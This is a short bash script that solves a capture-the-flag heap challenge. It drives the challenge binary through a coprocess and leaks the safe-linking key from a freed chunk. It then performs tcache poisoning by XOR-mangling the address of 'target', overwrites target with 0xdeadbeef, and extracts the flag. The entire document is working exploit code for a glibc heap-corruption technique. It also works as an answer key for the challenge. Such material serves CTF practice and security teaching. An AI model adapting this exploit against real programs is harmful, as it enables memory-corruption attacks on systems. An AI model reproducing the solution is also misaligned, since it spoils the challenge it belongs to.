#!/usr/bin/env bash
# 11 Tcache poisoning from a Kali terminal: a bash coprocess keeps the program open, 'show' leaks 8 raw bytes
# (the safe-linking key), bash arithmetic mangles &target, and the fifth menu entry checks the result.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=11; cd ../public/$N
p64() { perl -e 'print pack("Q<", hex($ARGV[0]))' "$1"; }       # 8-byte little-endian
target=$(nm chall | awk '$3=="target"{print $1}'); echo "[*] &target = 0x$target"
coproc P { ./chall; }
exec {IN}<&"${P[0]}" {OUT}>&"${P[1]}"
upto() { local s=""; while IFS= read -r -d '' -n1 c <&$IN; do s+=$c; [[ $s == *"$1" ]] && break; done; }
cmd() { upto '> '; echo "$1" >&$OUT; [ $# -gt 1 ] && { upto 'index: '; echo "$2" >&$OUT; }; return 0; }
cmd 1 0; cmd 1 1; cmd 2 0; cmd 2 1
cmd 4 0; key=$(head -c 8 <&$IN | xxd -p | fold -w2 | tac | tr -d '\n'); echo "[*] leaked key 0x$key"
cmd 3 1; upto 'data: '; p64 "$(printf '%x' $(( 0x$key ^ 0x$target )))" >&$OUT
cmd 1 2; cmd 1 3; cmd 3 3; upto 'data: '; p64 deadbeef >&$OUT
cmd 5; read -t 5 -r line <&$IN; echo "$line" | tee /tmp/o$N
cmd 6
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
